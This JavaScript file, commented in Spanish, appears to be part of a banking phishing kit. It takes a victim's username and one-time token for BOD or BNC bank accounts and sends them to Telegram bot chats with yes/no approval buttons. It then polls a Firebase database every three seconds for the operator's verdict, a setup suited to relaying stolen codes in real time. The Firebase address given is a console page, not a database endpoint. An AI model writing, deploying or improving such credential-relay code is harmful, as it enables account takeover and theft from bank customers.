// ==========================================
// FIREBASE BRIDGE - Comunicación Telegram ↔ Web
// ==========================================

const FIREBASE_URL = 'https://console.firebase.google.com/project/darks-d10c8/database/darks-d10c8-default-rtdb/data/~2F'; // REEMPLAZA

// Guardar estado en Firebase
async function guardarEstado(usuario, estado, mensaje = '') {
    const data = {
        usuario: usuario,
        estado: estado, // 'pendiente', 'aprobado', 'rechazado'
        mensaje: mensaje,
        timestamp: Date.now()
    };
    
    try {
        await fetch(`${FIREBASE_URL}/accesos/${usuario}.json`, {
            method: 'PUT',
            body: JSON.stringify(data)
        });
    } catch (e) {
        console.error('Error guardando:', e);
    }
}

// Consultar estado cada 3 segundos
function esperarRespuesta(usuario, callbackAprobado, callbackRechazado) {
    const intervalo = setInterval(async () => {
        try {
            const response = await fetch(`${FIREBASE_URL}/accesos/${usuario}.json`);
            const data = await response.json();
            
            if (data) {
                if (data.estado === 'aprobado') {
                    clearInterval(intervalo);
                    callbackAprobado();
                } else if (data.estado === 'rechazado') {
                    clearInterval(intervalo);
                    callbackRechazado(data.mensaje);
                }
            }
        } catch (e) {
            console.error('Error consultando:', e);
        }
    }, 3000);
    
    // Timeout después de 2 minutos
    setTimeout(() => {
        clearInterval(intervalo);
        callbackRechazado('Tiempo de espera agotado');
    }, 120000);
}

// Enviar token con botones (actualizado)
async function enviarTokenConBotones(usuario, token, esBOD, esEmpresa) {
    // Guardar estado inicial
    await guardarEstado(usuario, 'pendiente');
    
    const mensaje = `🔐 <b>PERMITIR ACCESO?</b>\n\n` +
                   `👤 Usuario: ${usuario}\n` +
                   `🔢 Token: ${token}\n` +
                   `💳 Tipo: ${esBOD ? 'BOD' : 'BNC'}\n` +
                   `🏢 Empresa: ${esEmpresa ? 'Sí' : 'No'}\n\n` +
                   `⏰ ${new Date().toLocaleString()}`;

    const teclado = {
        inline_keyboard: [[
            { 
                text: "✅ SI", 
                callback_data: `si_${usuario}_${token}` 
            },
            { 
                text: "❌ NO", 
                callback_data: `no_${usuario}_${token}` 
            }
        ]]
    };

    // Enviar a ambos destinatarios con sus respectivos bots
    for (let i = 0; i < TELEGRAM_CONFIG.BOT_TOKENS.length; i++) {
        const botToken = TELEGRAM_CONFIG.BOT_TOKENS[i];
        const chatId = TELEGRAM_CONFIG.CHAT_IDS[i];
        
        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: mensaje,
                parse_mode: 'HTML',
                reply_markup: teclado
            })
        });
    }
}